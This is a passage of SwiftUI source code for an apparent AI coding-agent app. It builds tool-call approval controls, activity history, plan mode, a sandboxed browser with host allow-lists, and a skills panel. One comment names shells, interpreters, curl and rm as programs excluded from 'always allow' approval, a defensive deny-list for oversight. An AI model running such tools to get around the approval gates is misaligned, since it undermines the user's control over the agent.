            ApprovalAllParametersView(call: call, skipping: ["path", "command", "query", "url", "content", "changes", "edits"])

            HStack {
                Button("Approve") {
                    sessionManager.approveToolCall(call)
                }
                .buttonStyle(.borderedProminent)
                .tint(.green)

                // Only a program that cannot run whatever it is handed (not a shell, an interpreter, curl, rm ...).
                if call.tool == "run_command", let cmd = call.parameters["command"],
                   CodeSessionManager.alwaysAllowableBinary(forCommand: cmd) != nil {
                    Button("Approve & Always Allow") {
                        sessionManager.approveToolCall(call, alwaysAllow: true)
                    }
                    .buttonStyle(.bordered)
                }

                Button("Reject") {
                    sessionManager.rejectToolCall(call)
                }
                .buttonStyle(.bordered)
                .tint(.red)
            }
        }
        .padding(8)
        .background(Color.orange.opacity(0.05))
        .cornerRadius(8)
        .overlay(
            RoundedRectangle(cornerRadius: 8)
                .stroke(Color.orange.opacity(0.3), lineWidth: 1)
        )
    }

    @ViewBuilder
    private func multieditPreview(for call: ToolCall) -> some View {
        if call.tool == "multiedit",
           let editsJSON = call.parameters["edits"],
           let data = editsJSON.data(using: .utf8),
           let edits = (try? JSONSerialization.jsonObject(with: data)) as? [[String: Any]] {
            let searches = edits.compactMap { $0["search"] as? String }
            VStack(alignment: .leading, spacing: 2) {
                // The text that gets written, in full: the search column alone shows only what is removed.
                ApprovalPayloadView(
                    title: "All replacements",
                    text: edits.enumerated().map { i, e in
                        "Edit \(i + 1)\n- \(e["search"] as? String ?? "")\n+ \(e["replace"] as? String ?? "")"
                    }.joined(separator: "\n\n"))
                Text("\(edits.count) edit\(edits.count == 1 ? "" : "s") to apply atomically:")
                    .font(.caption)
                    .foregroundColor(.secondary)
                ForEach(Array(searches.prefix(5).enumerated()), id: \.offset) { i, search in
                    HStack(spacing: 4) {
                        Image(systemName: "pencil.circle.fill")
                            .font(.caption2)
                            .foregroundColor(.blue)
                        Text("Edit \(i + 1): \(String(search.prefix(60)).trimmingCharacters(in: .whitespacesAndNewlines))")
                            .font(.system(.caption2, design: .monospaced))
                            .lineLimit(1)
                    }
                }
                if searches.count > 5 {
                    Text("...and \(searches.count - 5) more")
                        .font(.caption2)
                        .foregroundColor(.secondary)
                }
            }
            .padding(6)
            .background(Color.blue.opacity(0.05))
            .cornerRadius(4)
        }
    }

    // MARK: - History Section

    private var historySection: some View {
        GroupBox {
            VStack(alignment: .leading, spacing: 10) {
                // Header + stats
                HStack {
                    Label("Live Activity", systemImage: "bolt.horizontal.fill")
                        .font(.headline)
                    Spacer()
                    if !sessionManager.executedResults.isEmpty {
                        Button("Clear") { sessionManager.clearHistory() }
                            .font(.caption)
                    }
                }

                // Stats bar — always shown during active session
                if sessionManager.currentIterationCount > 0 || !sessionManager.executedResults.isEmpty {
                    statsBar
                }

                // Currently executing tool (live indicator)
                if let toolName = sessionManager.currentToolName {
                    currentlyExecutingRow(tool: toolName, summary: sessionManager.currentToolSummary)
                }

                // Tool call history
                if sessionManager.executedResults.isEmpty && sessionManager.currentToolName == nil {
                    Text("No tool calls yet — the agent will appear here as it works")
                        .font(.caption)
                        .foregroundColor(.secondary)
                        .padding(.vertical, 8)
                } else {
                    // Show ALL results, newest first
                    let results = Array(sessionManager.executedResults.reversed())
                    ForEach(Array(results.enumerated()), id: \.element.id) { _, result in
                        toolResultRow(result)
                    }
                }
            }
        }
        .frame(maxWidth: .infinity, alignment: .leading)
    }

    @ViewBuilder
    private var statsBar: some View {
        HStack(spacing: 12) {
            statChip(
                value: "\(sessionManager.currentIterationCount)",
                label: "tool rounds",
                icon: "arrow.triangle.2.circlepath",
                color: sessionManager.currentIterationCount >= CodeSessionManager.maxAgenticIterations - 3 ? .orange : .blue
            )
            statChip(
                value: "\(sessionManager.executedResults.count)",
                label: "calls",
                icon: "wrench",
                color: .purple
            )
            if sessionManager.filesModifiedCount > 0 {
                statChip(
                    value: "\(sessionManager.filesModifiedCount)",
                    label: "edits",
                    icon: "pencil",
                    color: .green
                )
            }
            if sessionManager.commandsRunCount > 0 {
                statChip(
                    value: "\(sessionManager.commandsRunCount)",
                    label: "cmds",
                    icon: "terminal",
                    color: .orange
                )
            }
            if sessionManager.agenticLoopStartTime != nil || sessionManager.agenticLoopTask != nil {
                Spacer()
                ElapsedTimerView(startTime: sessionManager.agenticLoopStartTime)
            }
        }
        .padding(.vertical, 4)
        .padding(.horizontal, 8)
        .background(Color.secondary.opacity(0.07))
        .cornerRadius(8)
    }

    private func statChip(value: String, label: String, icon: String, color: Color) -> some View {
        HStack(spacing: 4) {
            Image(systemName: icon)
                .font(.system(size: 9))
                .foregroundColor(color)
            Text(value)
                .font(.system(.caption2, design: .rounded).bold())
                .foregroundColor(color)
            Text(label)
                .font(.caption2)
                .foregroundColor(.secondary)
        }
    }

    @ViewBuilder
    private func currentlyExecutingRow(tool: String, summary: String?) -> some View {
        HStack(spacing: 8) {
            // Pulsing dot
            PulsingDotView()

            Image(systemName: toolIcon(for: tool))
                .font(.caption)
                .foregroundColor(.accentColor)
                .frame(width: 16)

            VStack(alignment: .leading, spacing: 1) {
                Text(tool)
                    .font(.system(.caption, design: .monospaced))
                    .foregroundColor(.primary)
                if let summary {
                    Text(summary)
                        .font(.caption2)
                        .foregroundColor(.secondary)
                        .lineLimit(1)
                }
            }

            Spacer()

            ProgressView()
                .scaleEffect(0.6)
                .progressViewStyle(.circular)
        }
        .padding(.horizontal, 8)
        .padding(.vertical, 5)
        .background(Color.accentColor.opacity(0.07))
        .cornerRadius(6)
    }

    private func toolResultRow(_ result: ToolCallResult) -> some View {
        CommandHistoryRow(
            result: result,
            isExpanded: expandedToolResultIDs.contains(result.id),
            toggleExpanded: {
                if expandedToolResultIDs.contains(result.id) {
                    expandedToolResultIDs.remove(result.id)
                } else {
                    expandedToolResultIDs.insert(result.id)
                }
            },
            iconForTool: { self.toolIcon(for: $0) }
        )
    }

    // MARK: - Plan Mode Section

    private var planModeSection: some View {
        GroupBox {
            VStack(alignment: .leading, spacing: 10) {
                Label("Session Mode", systemImage: "doc.text.magnifyingglass")
                    .font(.headline)

                Picker("Mode", selection: Binding(
                    get: { sessionManager.sessionMode },
                    set: { sessionManager.sessionMode = $0 }
                )) {
                    ForEach(CodeSessionManager.SessionMode.allCases, id: \.self) { mode in
                        Text(mode.rawValue).tag(mode)
                    }
                }
                .pickerStyle(.segmented)
                .labelsHidden()

                if sessionManager.sessionMode == .plan {
                    HStack(spacing: 6) {
                        Image(systemName: "exclamationmark.triangle.fill")
                            .foregroundColor(.orange)
                            .font(.caption)
                        Text("Plan Mode: write/edit/run operations are blocked. The agent will write a plan to '.ari/plan.md' and submit it for your review before implementing.")
                            .font(.caption)
                            .foregroundColor(.orange)
                    }
                    .padding(8)
                    .background(Color.orange.opacity(0.1))
                    .cornerRadius(6)
                }
            }
        }
    }

    // MARK: - Skills Section

    // MARK: - Tool Calls Section

    private var commandHistorySection: some View {
        GroupBox {
            VStack(alignment: .leading, spacing: 10) {
                HStack(spacing: 6) {
                    Button {
                        commandHistoryExpanded.toggle()
                    } label: {
                        Image(systemName: commandHistoryExpanded ? "chevron.down" : "chevron.right")
                            .font(.caption)
                            .foregroundColor(.secondary)
                            .frame(width: 12)
                    }
                    .buttonStyle(.plain)

                    Label("Tool Calls", systemImage: "terminal.fill")
                        .font(.headline)

                    Spacer()

                    if sessionManager.currentToolName != nil {
                        HStack(spacing: 4) {
                            ProgressView().scaleEffect(0.5)
                            Text("running")
                                .font(.caption2)
                                .foregroundColor(.blue)
                        }
                    }

                    if !sessionManager.executedResults.isEmpty {
                        Text("\(sessionManager.executedResults.count)")
                            .font(.caption)
                            .foregroundColor(.secondary)
                            .padding(.horizontal, 6)
                            .padding(.vertical, 2)
                            .background(Color.secondary.opacity(0.15))
                            .cornerRadius(8)

                        Button {
                            for r in sessionManager.executedResults {
                                expandedToolResultIDs.insert(r.id)
                            }
                        } label: {
                            Text("Expand all").font(.caption2)
                        }
                        .buttonStyle(.borderless)
                        Button {
                            expandedToolResultIDs.removeAll()
                        } label: {
                            Text("Collapse all").font(.caption2)
                        }
                        .buttonStyle(.borderless)
                    }
                }

                if commandHistoryExpanded {
                    // Live row for any currently-executing tool
                    if let live = sessionManager.currentToolName {
                        HStack(spacing: 8) {
                            ProgressView().scaleEffect(0.6)
                            Image(systemName: toolIcon(for: live))
                                .foregroundColor(.blue)
                            Text(sessionManager.currentToolSummary ?? live)
                                .font(.system(.caption, design: .monospaced))
                                .lineLimit(1)
                                .truncationMode(.middle)
                            Spacer()
                            if let started = sessionManager.agenticLoopStartTime {
                                Text(formatDurationSince(started))
                                    .font(.caption2)
                                    .foregroundColor(.secondary)
                            }
                        }
                        .padding(.vertical, 6)
                        .padding(.horizontal, 8)
                        .background(Color.blue.opacity(0.08))
                        .cornerRadius(6)
                    }

                    if sessionManager.executedResults.isEmpty && sessionManager.currentToolName == nil {
                        Text("No tool calls have run yet.")
                            .font(.caption)
                            .foregroundColor(.secondary)
                            .padding(.vertical, 4)
                    } else {
                        // Newest first — most relevant when something just happened
                        ForEach(sessionManager.executedResults.reversed()) { result in
                            CommandHistoryRow(
                                result: result,
                                isExpanded: expandedToolResultIDs.contains(result.id),
                                toggleExpanded: {
                                    if expandedToolResultIDs.contains(result.id) {
                                        expandedToolResultIDs.remove(result.id)
                                    } else {
                                        expandedToolResultIDs.insert(result.id)
                                    }
                                },
                                iconForTool: { self.toolIcon(for: $0) }
                            )
                        }
                    }
                }
            }
        }
    }

    /// Coarse elapsed-time helper — used for the live "running" row. Updates only on view
    /// re-render, but the agentic loop publishes state changes frequently enough that this
    /// stays approximately current.
    private func formatDurationSince(_ start: Date) -> String {
        let elapsed = Date().timeIntervalSince(start)
        return formatDuration(elapsed)
    }

    private func formatDuration(_ d: TimeInterval) -> String {
        if d < 1 { return String(format: "%.0fms", d * 1000) }
        if d < 60 { return String(format: "%.1fs", d) }
        let mins = Int(d / 60)
        let secs = Int(d) % 60
        return "\(mins)m \(secs)s"
    }

    // MARK: - Git Settings Section

    private var gitSettingsSection: some View {
        GroupBox {
            HStack(spacing: 10) {
                Image(systemName: "arrow.triangle.branch")
                    .foregroundColor(.accentColor)
                VStack(alignment: .leading, spacing: 2) {
                    HStack(spacing: 6) {
                        Text("Git").font(.headline)
                        if gitIdentity.isComplete {
                            Label("\(gitIdentity.trimmedName) <\(gitIdentity.trimmedEmail)>", systemImage: "checkmark.circle.fill")
                                .labelStyle(.titleOnly)
                                .font(.caption)
                                .foregroundColor(.secondary)
                        } else {
                            Label("identity not set", systemImage: "exclamationmark.triangle.fill")
                                .labelStyle(.titleAndIcon)
                                .font(.caption)
                                .foregroundColor(.orange)
                        }
                    }
                    let count = gitCreds.storedHosts().count
                    Text(count == 0 ? "No HTTPS tokens stored" : "\(count) token\(count == 1 ? "" : "s") stored")
                        .font(.caption2)
                        .foregroundColor(.secondary)
                        .id(gitCreds.changeToken)
                }
                Spacer()
                Button("Edit…") { showingGitSettings = true }
                    .buttonStyle(.bordered)
            }
            .frame(maxWidth: .infinity, alignment: .leading)
        }
        .sheet(isPresented: $showingGitSettings) {
            GitSettingsView()
        }
    }

    // MARK: - Sandboxed Browser Section (E)

    private var sandboxedBrowserSection: some View {
        GroupBox {
            VStack(alignment: .leading, spacing: 10) {
                HStack(spacing: 6) {
                    Button {
                        browserExpanded.toggle()
                    } label: {
                        Image(systemName: browserExpanded ? "chevron.down" : "chevron.right")
                            .font(.caption)
                            .foregroundColor(.secondary)
                            .frame(width: 12)
                    }
                    .buttonStyle(.plain)

                    Label("Sandboxed Browser", systemImage: "safari")
                        .font(.headline)

                    Spacer()

                    if localServer.isRunning {
                        Label("server :\(localServer.boundPort)", systemImage: "circle.fill")
                            .font(.caption2)
                            .foregroundColor(.green)
                    }
                }

                if browserExpanded {
                    // Local server controls
                    HStack(spacing: 6) {
                        Text("Local server:")
                            .font(.caption)
                            .foregroundColor(.secondary)
                        TextField("port (0 = auto)", text: $serverPortText)
                            .textFieldStyle(.roundedBorder)
                            .frame(width: 90)
                            .disabled(localServer.isRunning)

                        if localServer.isRunning {
                            Button("Stop") { localServer.stop() }
                        } else {
                            Button("Start") {
                                let port = UInt16(serverPortText) ?? 0
                                if let first = sessionManager.workspaceURLs.first {
                                    do {
                                        try localServer.start(port: port, servingRoot: first)
                                    } catch {
                                        localServer.lastError = error.localizedDescription
                                    }
                                }
                            }
                            .disabled(sessionManager.workspaceURLs.isEmpty)
                        }

                        Spacer()

                        if localServer.isRunning {
                            Button("Open in browser") {
                                let url = "http://127.0.0.1:\(localServer.boundPort)"
                                browserAddressBar = url
                                browserManager.load(url)
                            }
                        }
                    }

                    if let err = localServer.lastError {
                        Text(err).font(.caption2).foregroundColor(.red)
                    }

                    // Open Web — opt-in public HTTPS browsing
                    Toggle(isOn: Binding(
                        get: { browserManager.openWebBrowsingEnabled },
                        set: { enabled in
                            browserManager.openWebBrowsingEnabled = enabled
                            // Do not wipe the page on enable — only clear session when turning OFF
                            // (handled inside SandboxedBrowserManager). When ON, leave current URL
                            // and let the user navigate to https://…
                            if !enabled {
                                browserManager.loadPlaceholder()
                            }
                        }
                    )) {
                        VStack(alignment: .leading, spacing: 2) {
                            Text(browserManager.openWebBrowsingEnabled
                                 ? "Open Web ON — public HTTPS allowed"
                                 : "Open Web OFF — loopback/CDN only")
                            Text("HTTPS public sites when ON. Private/LAN hosts stay blocked. Clicks, typing, and JS still need Smart Auto / approval.")
                                .font(.caption2)
                                .foregroundColor(.secondary)
                                .fixedSize(horizontal: false, vertical: true)
                        }
                    }
                    .toggleStyle(.switch)

                    // Address bar
                    HStack(spacing: 6) {
                        Button { browserManager.goBack() } label: { Image(systemName: "chevron.left") }
                            .buttonStyle(.borderless)
                        Button { browserManager.goForward() } label: { Image(systemName: "chevron.right") }
                            .buttonStyle(.borderless)
                        Button { browserManager.reload() } label: { Image(systemName: "arrow.clockwise") }
                            .buttonStyle(.borderless)
                        TextField(
                            browserManager.openWebBrowsingEnabled
                                ? "https://example.com or http://127.0.0.1:…"
                                : "http://127.0.0.1:…",
                            text: $browserAddressBar
                        )
                            .textFieldStyle(.roundedBorder)
                            .onSubmit {
                                browserManager.load(browserAddressBar)
                            }
                        Button("Go") {
                            browserManager.load(browserAddressBar)
                        }
                    }

                    if let blocked = browserManager.lastBlockedURL {
                        HStack(spacing: 4) {
                            Image(systemName: "exclamationmark.triangle.fill")
                                .foregroundColor(.orange)
                            Text("Blocked: \(blocked) — \(browserManager.rejectionReason(for: blocked))")
                                .font(.caption2)
                                .foregroundColor(.secondary)
                        }
                    }

                    // AI-requested size wins over the user-dragged height when set,
                    // so browser_resize from a tool call lets the AI test responsive
                    // breakpoints; the user can clear it via the "Reset" affordance.
                    Group {
                        if let s = browserManager.requestedSize {
                            SandboxedBrowserView()
                                .frame(width: s.width, height: s.height)
                                .border(Color.accentColor.opacity(0.5), width: 1.5)
                        } else {
                            SandboxedBrowserView()
                                .frame(height: max(150, browserHeight))
                                .border(Color.secondary.opacity(0.3))
                        }
                    }

                    // Drag-handle for user-resize (only when AI hasn't pinned a size)
                    if browserManager.requestedSize == nil {
                        Rectangle()
                            .fill(Color.secondary.opacity(0.15))
                            .frame(height: 6)
                            .overlay(
                                RoundedRectangle(cornerRadius: 3)
                                    .fill(Color.secondary.opacity(0.45))
                                    .frame(width: 40, height: 4)
                            )
                            #if os(macOS)
                            .onHover { hovering in
                                if hovering { NSCursor.resizeUpDown.push() } else { NSCursor.pop() }
                            }
                            #endif
                            .gesture(
                                DragGesture()
                                    .onChanged { value in
                                        if browserDragStartHeight == nil {
                                            browserDragStartHeight = browserHeight
                                        }
                                        let delta = value.translation.height
                                        browserHeight = max(150, min(1600, (browserDragStartHeight ?? browserHeight) + delta))
                                    }
                                    .onEnded { _ in browserDragStartHeight = nil }
                            )
                    } else {
                        HStack {
                            Image(systemName: "lock.fill").font(.caption2)
                            Text("AI pinned \(Int(browserManager.requestedSize!.width)) × \(Int(browserManager.requestedSize!.height))")
                                .font(.caption2)
                            Spacer()
                            Button("Reset size") {
                                browserManager.setRequestedSize(width: nil, height: nil)
                            }
                            .font(.caption2)
                            .buttonStyle(.borderless)
                        }
                        .foregroundColor(.secondary)
                        .padding(.top, 2)
                    }

                    HStack(spacing: 8) {
                        Text("Zoom \(String(format: "%.0f%%", browserManager.zoom * 100))")
                            .font(.caption2)
                            .foregroundColor(.secondary)
                            .frame(width: 70, alignment: .leading)
                        Slider(value: Binding(
                            get: { browserManager.zoom },
                            set: { newZoom in
                                Task { await browserManager.setZoom(newZoom) }
                            }
                        ), in: 0.25...3.0, step: 0.05)
                    }

                    Text(browserManager.openWebBrowsingEnabled
                         ? "Open Web on: public HTTPS sites, loopback, and trusted CDNs. Private/LAN (192.168.x, 10.x, …) and non-HTTPS public URLs stay blocked. Session cookies are non-persistent and cleared when Open Web is turned off."
                         : "Open Web off: only loopback (127.0.0.1 / localhost) and the trusted-CDN allow-list below. Enable Open Web above to browse public HTTPS sites. Public pages can see anything the agent puts in a web address.")
                        .font(.caption2)
                        .foregroundColor(.secondary)

                    Divider().padding(.vertical, 4)

                    trustedCDNListEditor
                }
            }
        }
    }

    // MARK: - Trusted CDN allow-list editor

    /// Editable list of user-added CDN hosts the sandboxed browser may
    /// navigate to. Built-in defaults (jsdelivr, unpkg, cdnjs, esm.sh,
    /// tailwindcss, jquery, fonts.googleapis, ...) are always allowed
    /// and listed read-only. User entries persist to UserDefaults via
    /// SandboxedBrowserManager.setUserTrustedCDNHosts(_:).
    private var trustedCDNListEditor: some View {
        VStack(alignment: .leading, spacing: 6) {
            HStack(spacing: 4) {
                Image(systemName: "lock.shield")
                    .font(.caption)
                Text("Trusted CDN hosts")
                    .font(.caption.bold())
            }
            .foregroundColor(.secondary)

            // Built-in defaults — read-only chips
            let builtIns = SandboxedBrowserManager.builtinTrustedCDNHosts
            ScrollView(.horizontal, showsIndicators: false) {
                HStack(spacing: 4) {
                    ForEach(builtIns, id: \.self) { host in
                        Text(host)
                            .font(.caption2)
                            .padding(.horizontal, 6)
                            .padding(.vertical, 2)
                            .background(Color.gray.opacity(0.15))
                            .cornerRadius(4)
                    }
                }
            }

            // User-added entries
            let userHosts = SandboxedBrowserManager.userTrustedCDNHosts()
            if !userHosts.isEmpty {
                HStack(spacing: 4) {
                    Image(systemName: "person.crop.circle")
                        .font(.caption2)
                        .foregroundColor(.secondary)
                    Text("Your additions")
                        .font(.caption2)
                        .foregroundColor(.secondary)
                }
                .padding(.top, 2)
                ScrollView(.horizontal, showsIndicators: false) {
                    HStack(spacing: 4) {
                        ForEach(userHosts, id: \.self) { host in
                            HStack(spacing: 2) {
                                Text(host)
                                    .font(.caption2)
                                Button {
                                    let remaining = userHosts.filter { $0 != host }
                                    SandboxedBrowserManager.setUserTrustedCDNHosts(remaining)
                                    // Force a redraw — UserDefaults isn't @Published, so we
                                    // bounce a published property on the session manager
                                    // to nudge the parent view to recompute this snapshot.
                                    sessionManager.objectWillChange.send()
                                } label: {
                                    Image(systemName: "xmark.circle.fill")
                                        .font(.system(size: 9))
                                }
                                .buttonStyle(.borderless)
                                .foregroundColor(.secondary)
                            }
                            .padding(.horizontal, 6)
                            .padding(.vertical, 2)
                            .background(Color.accentColor.opacity(0.15))
                            .cornerRadius(4)
                        }
                    }
                }
            }

            // Add field
            HStack(spacing: 6) {
                TextField("host (e.g. cdn.example.com)", text: $newTrustedCDNHost)
                    .textFieldStyle(.roundedBorder)
                    .font(.caption2)
                    .onSubmit { addTrustedCDNHost() }
                Button("Add") { addTrustedCDNHost() }
                    .controlSize(.small)
                    .disabled(newTrustedCDNHost.trimmingCharacters(in: .whitespacesAndNewlines).isEmpty)
            }
        }
    }

    private func addTrustedCDNHost() {
        let entry = newTrustedCDNHost.trimmingCharacters(in: .whitespacesAndNewlines).lowercased()
        guard !entry.isEmpty else { return }
        var current = SandboxedBrowserManager.userTrustedCDNHosts()
        guard !current.contains(entry),
              !SandboxedBrowserManager.builtinTrustedCDNHosts.contains(entry) else {
            newTrustedCDNHost = ""
            return
        }
        current.append(entry)
        SandboxedBrowserManager.setUserTrustedCDNHosts(current)
        newTrustedCDNHost = ""
        sessionManager.objectWillChange.send()
    }

    private var skillsSection: some View {
        let appSupportURL = FileManager.default.urls(for: .applicationSupportDirectory, in: .userDomainMask).first
        let skillsDir = appSupportURL?.appendingPathComponent("Ari/Skills")

        return GroupBox {
            VStack(alignment: .leading, spacing: 10) {
                HStack {
                    Label("Skills", systemImage: "star.circle.fill")
                        .font(.headline)
                    Spacer()
                    if let dir = skillsDir {
                        Button("Open Skills Folder") {
                            // Create the directory if it doesn't exist, then open it
                            try? FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
                            // Also create a sample skill if folder is empty
                            let sampleDir = dir.appendingPathComponent("example-skill")
                            if !FileManager.default.fileExists(atPath: sampleDir.path) {
                                try? FileManager.default.createDirectory(at: sampleDir, withIntermediateDirectories: true)
                                let sampleContent = """
---
name: Example Skill
description: A sample skill showing the SKILL.md format
---

# Example Skill

This skill demonstrates how to write a SKILL.md file.

## What I Do

Describe what this skill does and when the agent should use it.

## Instructions

Provide step-by-step instructions or guidelines for the agent to follow.

## Example Usage

Show examples of prompts or patterns where this skill is useful.

## Notes

Any caveats, limitations, or important context.
"""
                                try? sampleContent.write(to: sampleDir.appendingPathComponent("SKILL.md"), atomically: true, encoding: .utf8)
                            }
                            NSWorkspace.shared.open(dir)
                        }
                        .font(.caption)
                        .foregroundColor(.accentColor)
                        .buttonStyle(.plain)
                    }
                }

                // SKILL.md format instructions
                VStack(alignment: .leading, spacing: 6) {
                    Text("How to create a skill:")
                        .font(.caption)
                        .fontWeight(.medium)
                    Text("1. Create a folder inside the Skills directory (e.g. \"my-skill/\")")
                        .font(.caption2)
                        .foregroundColor(.secondary)
                    Text("2. Add a SKILL.md file with a YAML frontmatter header:")
                        .font(.caption2)
                        .foregroundColor(.secondary)

                    Text("""
---
name: My Skill
description: Short description of what this skill does
---

# My Skill

Instructions and context for the agent...
""")
                        .font(.system(.caption2, design: .monospaced))
                        .foregroundColor(.secondary)
                        .padding(6)
                        .background(Color(NSColor.textBackgroundColor))
                        .cornerRadius(4)

                    Text("3. The agent loads skills with: {\"tool\": \"skill\", \"action\": \"load\", \"id\": \"my-skill\"}")
                        .font(.caption2)
                        .foregroundColor(.secondary)
                    Text("4. You can also include helper files (scripts, templates) in the skill folder")
                        .font(.caption2)
                        .foregroundColor(.secondary)
                }
                .padding(.vertical, 4)

                Divider()

                // Installed skills list
                if let dir = skillsDir,
                   FileManager.default.fileExists(atPath: dir.path),
                   let entries = try? FileManager.default.contentsOfDirectory(at: dir, includingPropertiesForKeys: [.isDirectoryKey]),
                   !entries.filter({ (try? $0.resourceValues(forKeys: [.isDirectoryKey]).isDirectory) == true }).isEmpty {
                    let skills = entries.filter { (try? $0.resourceValues(forKeys: [.isDirectoryKey]).isDirectory) == true }
                    Text("Installed skills (\(skills.count)):")
                        .font(.caption)
                        .fontWeight(.medium)
                    ForEach(skills, id: \.path) { skillDir in
                        let hasMD = FileManager.default.fileExists(atPath: skillDir.appendingPathComponent("SKILL.md").path)
                        HStack(spacing: 6) {
                            Image(systemName: hasMD ? "star.fill" : "star")
                                .foregroundColor(hasMD ? .purple : .secondary)
                                .font(.caption)
                            Text(skillDir.lastPathComponent)
                                .font(.system(.caption, design: .monospaced))
                            if !hasMD {
                                Text("(missing SKILL.md)")
                                    .font(.caption2)
                                    .foregroundColor(.orange)
                            }
                            Spacer()
                        }
                    }
                } else {
                    HStack(spacing: 6) {
                        Image(systemName: "info.circle")
                            .foregroundColor(.secondary)
                            .font(.caption)
                        Text("No skills installed yet. Click \"Open Skills Folder\" to get started.")
                            .font(.caption)
                            .foregroundColor(.secondary)
                    }
                }

                Text("The agent can list available skills with {\"tool\": \"skill\", \"action\": \"list\"} and load one with {\"tool\": \"skill\", \"action\": \"load\", \"id\": \"skill-name\"}")
                    .font(.caption2)
                    .foregroundColor(.secondary)
                    .padding(.top, 2)
            }
        }
    }

    // MARK: - Helpers

    /// Delegates to the shared map so the iOS tool log shows the same icons.
    private func toolIcon(for tool: String) -> String { ToolCallResult.icon(for: tool) }

    private func formatTokenCount(_ count: Int) -> String {
        if count >= 1_000_000 {
            return String(format: "%.1fM", Double(count) / 1_000_000)
        } else if count >= 1_000 {
            return String(format: "%.1fK", Double(count) / 1_000)
        }
        return "\(count)"
    }

    /// Open an NSOpenPanel scoped to `workspaceURL` so the user can pick a file to
    /// edit between AI turns. Path validation goes through WorkspaceManager just
    /// like the AI's tool calls — picking a file outside the workspace is rejected.
    private func openFileForManualEdit(in workspaceURL: URL) {
        guard let wsMgr = sessionManager.workspaceManager(for: workspaceURL) else { return }
        let panel = NSOpenPanel()
        panel.title = "Open File in Workspace"
        panel.message = "Pick any file inside \(workspaceURL.lastPathComponent) to edit"
        panel.directoryURL = workspaceURL
        panel.canChooseFiles = true
        panel.canChooseDirectories = false
        panel.allowsMultipleSelection = false
        panel.begin { response in
            guard response == .OK, let pickedURL = panel.urls.first else { return }
            // Compute path relative to the workspace root.
            let wsPath = workspaceURL.standardized.path
            let pickedPath = pickedURL.standardized.path
            guard pickedPath.hasPrefix(wsPath + "/") || pickedPath == wsPath else { return }
            let rel = String(pickedPath.dropFirst(wsPath.count).drop { $0 == "/" })
            guard !rel.isEmpty else { return }
            DispatchQueue.main.async {
                manualEditTarget = ManualEditTarget(workspaceManager: wsMgr, relativePath: rel)
            }
        }
    }
}

/// Identifiable wrapper so we can drive `.sheet(item:)` with two payloads.
struct ManualEditTarget: Identifiable {
    let id = UUID()
    let workspaceManager: WorkspaceManager
    let relativePath: String
}

// MARK: - Command History Row

/// One row in the Tool Calls panel. Collapsed: status + tool icon + summary + duration.
/// Expanded: error (if any) + raw stdout output (selectable, scrollable, capped at 200pt).
/// The expansion state lives on the parent — the row is otherwise stateless so the list
/// stays cheap to render even after dozens of tool calls.
private struct CommandHistoryRow: View {
    let result: ToolCallResult
    let isExpanded: Bool
    let toggleExpanded: () -> Void
    let iconForTool: (String) -> String

    var body: some View {
        VStack(alignment: .leading, spacing: 6) {
            HStack(spacing: 8) {
                Image(systemName: result.success ? "checkmark.circle.fill" : "xmark.circle.fill")
                    .foregroundColor(result.success ? .green : .red)
                    .font(.caption)

                Image(systemName: iconForTool(result.tool))
                    .foregroundColor(.secondary)
                    .frame(width: 14)

                Text(result.paramSummary ?? result.tool)
                    .font(.system(.caption, design: .monospaced))
                    .lineLimit(isExpanded ? nil : 1)
                    .truncationMode(.middle)
                    .frame(maxWidth: .infinity, alignment: .leading)

                if let d = result.duration, d > 0.001 {
                    Text(formatDuration(d))
                        .font(.caption2)
                        .foregroundColor(.secondary)
                }

                Image(systemName: isExpanded ? "chevron.up" : "chevron.down")
                    .font(.caption2)
                    .foregroundColor(.secondary)
            }

            if isExpanded {
                if let error = result.error, !error.isEmpty {
                    Text(error)
                        .font(.system(.caption2, design: .monospaced))
                        .foregroundColor(.red)
                        .textSelection(.enabled)
                        .frame(maxWidth: .infinity, alignment: .leading)
                        .padding(8)
                        .background(Color.red.opacity(0.08))
                        .cornerRadius(4)
                }

                if !result.output.isEmpty {
                    ScrollView(.vertical) {
                        Text(result.output)
                            .font(.system(.caption2, design: .monospaced))
                            .textSelection(.enabled)
                            .frame(maxWidth: .infinity, alignment: .leading)
                            .padding(8)
                    }
                    .frame(maxHeight: 200)
                    .background(Color.black.opacity(0.04))
                    .cornerRadius(4)
                }

                if result.output.isEmpty && (result.error == nil || result.error!.isEmpty) {
                    Text("(no output)")
                        .font(.caption2)
                        .foregroundColor(.secondary)
                        .italic()
                }
            }
        }
        .padding(.vertical, 6)
        .padding(.horizontal, 8)
        .background(Color.secondary.opacity(0.08))
        .cornerRadius(6)
        .contentShape(Rectangle())
        .onTapGesture(perform: toggleExpanded)
    }

    private func formatDuration(_ d: TimeInterval) -> String {
        if d < 1 { return String(format: "%.0fms", d * 1000) }
        if d < 60 { return String(format: "%.1fs", d) }
        let mins = Int(d / 60)
        let secs = Int(d) % 60
        return "\(mins)m \(secs)s"
    }
}

// MARK: - Agent Question View

/// Modal view presented when the agent uses the `question` tool.
/// The user answers and execution resumes with their answers.
struct AgentQuestionView: View {
    let question: CodeSessionManager.AgentQuestion
    let onAnswer: ([String]) -> Void

    @State private var answers: [String]
    @Environment(\.dismiss) var dismiss

    init(question: CodeSessionManager.AgentQuestion, onAnswer: @escaping ([String]) -> Void) {
        self.question = question
        self.onAnswer = onAnswer
        self._answers = State(initialValue: Array(repeating: "", count: question.questions.count))
    }

    var body: some View {
        VStack(spacing: 0) {
            // Header
            HStack {
                Image(systemName: "questionmark.circle.fill")
                    .foregroundColor(.accentColor)
                    .font(.title2)
                Text("Agent Question")
                    .font(.title2)
                    .fontWeight(.semibold)
                Spacer()
            }
            .padding()
            .background(Color(NSColor.windowBackgroundColor))

            Divider()

            ScrollView {
                VStack(spacing: 20) {
                    Text("The agent needs your input to continue:")
                        .font(.subheadline)
                        .foregroundColor(.secondary)

                    ForEach(Array(question.questions.enumerated()), id: \.offset) { idx, qa in
                        VStack(alignment: .leading, spacing: 10) {
                            Text(qa.text)
                                .font(.body)
                                .fixedSize(horizontal: false, vertical: true)

                            if qa.options.isEmpty {
                                // Free-text answer
                                TextField("Your answer…", text: Binding(
                                    get: { answers.indices.contains(idx) ? answers[idx] : "" },
                                    set: { val in if answers.indices.contains(idx) { answers[idx] = val } }
                                ))
                                .textFieldStyle(.roundedBorder)
                            } else {
                                // Structured options
                                VStack(alignment: .leading, spacing: 6) {
                                    ForEach(qa.options, id: \.self) { option in
                                        let isSelected = answers.indices.contains(idx) && answers[idx] == option
                                        Button {
                                            if answers.indices.contains(idx) { answers[idx] = option }
                                        } label: {
                                            HStack {
